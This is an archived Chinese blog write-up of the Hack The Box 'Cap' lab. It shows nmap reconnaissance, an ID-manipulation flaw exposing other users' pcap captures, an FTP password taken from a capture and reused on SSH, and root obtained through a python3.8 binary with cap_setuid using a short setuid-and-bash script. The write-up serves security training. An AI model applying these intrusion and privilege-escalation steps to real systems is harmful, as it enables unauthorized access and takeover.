---
title: Cap HTB
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/08/12/cap-htb
published_at: '2026-08-12'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: Cap HTB 来自htb。 Task1 How many TCP ports …
license: 版权归原作者所有
content_hash: sha256:80e127804f2e24029765df20dddae410629f238055adbef275a07e99e7ef89c9
---

> **原文标题**：Cap HTB
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/08/12/cap-htb>
> **发布日期**：2026-08-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年8月12日2026年8月12日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

# Cap HTB

来自htb。

## Task1

How many TCP ports are open?

```bash
sudo nmap --min-rate 10000 10.129.23.129

┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap --min-rate 10000 10.129.23.129
[sudo] password for qingshu:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-11 09:05 +0800
Nmap scan report for 10.129.23.129
Host is up (1.0s latency).
Not shown: 997 closed tcp ports (reset)
PORT   STATE SERVICE
21/tcp open  ftp
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 6.13 seconds
```

3

ftp是文件传输服务

## Task2

After running a “Security Snapshot”, the browser is redirected to a path of the format `/[something]/[id]`, where `[id]` represents the id number of the scan. What is the `[something]`?

进行详细信息扫描：

```bahs
sudo nmap -sT -sC -sV -O -p22,80,21,99 10.129.23.129
┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap -sT -sC -sV -p22,80,21,99 10.129.23.129
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-11 09:11 +0800
Nmap scan report for 10.129.23.129
Host is up (0.71s latency).

PORT   STATE  SERVICE  VERSION
21/tcp open   ftp      vsftpd 3.0.3
22/tcp open   ssh      OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 fa:80:a9:b2:ca:3b:88:69:a4:28:9e:39:0d:27:d5:75 (RSA)
|   256 96:d8:f8:e3:e8:f7:71:36:c5:49:d5:9d:b6:a4:c9:0c (ECDSA)
|_  256 3f:d0:ff:91:eb:3b:f6:e1:9f:2e:8d:de:b3:de:b2:18 (ED25519)
80/tcp open   http     Gunicorn
|_http-title: Security Dashboard
|_http-server-header: gunicorn
99/tcp closed metagram
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 55.46 seconds
```

linux，vsftp:ftp服务端。80端口web网站。

udp扫描：

```bash
sudo nmap -sU --top-ports 100 10.129.23.129

┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap -sU --top-ports 100 10.129.23.129
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-11 09:12 +0800
Nmap scan report for 10.129.23.129
Host is up (0.48s latency).
Not shown: 98 closed udp ports (port-unreach)
PORT   STATE         SERVICE
9/udp  open|filtered discard
68/udp open|filtered dhcpc

Nmap done: 1 IP address (1 host up) scanned in 102.20 seconds
```

dhcp是管理Ip分配的

漏洞脚本扫描：

```bash
sudo nmap --script=vuln -p22,80,21 10.129.23.129
```

有点久

打开网页：

![image-20260811092640208](./images/02.webp)

Template by Colorlib.意味着血染模板来 Colorlib.

打开侧边栏

![image-20260811092953002](./images/03.webp)

可以下载一个浏览包：

![image-20260811093115180](./images/04.webp)

Task3答案：data

![image-20260811093423581](./images/05.webp)

漏洞脚本还在扫描，似乎已经卡住了。

## Task4

Are you able to get to other users’ scans?

从网页看到这台靶机还在内网运行其它服务

![image-20260811094145918](./images/06.webp)

修改了/data/2能下载2.pcap

![image-20260811094527075](./images/07.webp)

所以task3:+1:

yes

:smiley:

## Task4

What is the ID of the PCAP file that contains sensative data?

第一个流量包只出现了两次http协议，其它都是tcp连接。

第二个没有。

认为有很多，但是手动尝试要很久，尝试拿搅拌试探，发现有0.pacp:

![image-20260812102422966](./images/08.webp)

USER :nathan

PASSWD :Buck3tH4TF0RM3!

## Task5

Which application layer protocol in the pcap file can the sensetive data be found in?

FTP

## Task6

We’ve managed to collect nathan’s FTP password. On what other service does this password work?

SSH

登录nathan:

![image-20260812103309412](./images/09.webp)

```bash
nathan@cap:~$ pwd
/home/nathan
nathan@cap:~$ whoami
nathan
nathan@cap:~$ hostname
cap
nathan@cap:~$ ls
user.txt
nathan@cap:~$ cat user.txt
3792c4c2e01ece168d04186d3c401ebf
```

查看权限

```bash
nathan@cap:~$ sudo -l
[sudo] password for nathan:
Sorry, user nathan may not run sudo on cap.
nathan@cap:~$ sudo -l
[sudo] password for nathan:
Sorry, user nathan may not run sudo on cap.
```

没有查看权限。

## Task8

What is the full path to the binary on this machine has special capabilities that can be abused to obtain root privileges?

使用[PEASS-ng/linPEAS/README.md at master · peass-ng/PEASS-ng](https://github.com/peass-ng/PEASS-ng/blob/master/linPEAS/README.md)

来寻找可以提权的文件，除此以外还有：

getcap:

显示文件的能力（capabilities）**getcap命令** 用于查看文件的能力（capabilities）。在 Linux 中，文件的能力是一种权限控制机制，可以赋予普通文件特定的特权操作，而无需完全的 root 权限。

查看

```bash
nathan@cap:~$ getcap -r / 2>/dev/null
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
/usr/bin/ping = cap_net_raw+ep
/usr/bin/traceroute6.iputils = cap_net_raw+ep
/usr/bin/mtr-packet = cap_net_raw+ep
/usr/lib/x86_64-linux-gnu/gstreamer1.0/gstreamer-1.0/gst-ptp-helper = cap_net_bind_service,cap_net_admin+ep
nathan@cap:~$
```

`cap_setuid` 允许改变用户 UID。

如果一个可执行文件拥有 `cap_setuid`，并且普通用户可以执行它，那么它理论上可以把自身进程切换到 root 用户。

```bash
nathan@cap:~$ nano exp.py
nathan@cap:~$ /usr/bin/python3.8 exp.py
nathan@cap:~$ ls
exp.py  user.txt
nathan@cap:~$ nano exp.py
nathan@cap:~$ /usr/bin/python3.8 exp.py
root@cap:~# cat exp.py
import os
os.setuid(0)
os.system("/bin/bash")
root@cap:~#
```

成功

![image-20260812113211760](./images/10.webp)

总结：

考察nmap 信息收集，流量包的读取使用，网页路径识别，getcap的使用，以及认识了一个自动识别能提权文件的脚本，编写python脚本获取root

[Cap HTB](https://grrchmy.cn/2026/08/12/cap-htb/)
<https://grrchmy.cn/2026/08/12/cap-htb/>

作者
:   清屿

发布于
:   2026年8月12日

更新于
:   2026年8月12日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#HTB](https://grrchmy.cn/tag/htb/)
